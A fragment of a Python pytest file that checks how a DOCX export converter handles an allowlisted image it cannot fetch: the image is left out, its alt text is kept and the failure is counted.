    )
    assert len(document.inline_shapes) == 1


@pytest.mark.unit
def test_docx_degrades_unfetchable_allowlisted_images(
    allowlisted_settings, monkeypatch: pytest.MonkeyPatch
) -> None:
    from export.image_fetcher import FetchFailure

    monkeypatch.setattr(
        "export.docx_converter.fetch_allowed_image",
        lambda url: FetchFailure(reason="forbidden"),
    )
    image_failures: dict[str, int] = {}
    document = _load_docx(
        convert_docx(
            '<p><img src="https://www.muenchen.de/logo.png" alt="Logo"></p>',
            image_failures,
        )
    )
    assert len(document.inline_shapes) == 0
    assert _run_by_text(document, "Logo")
    assert image_failures == {"forbidden": 1}
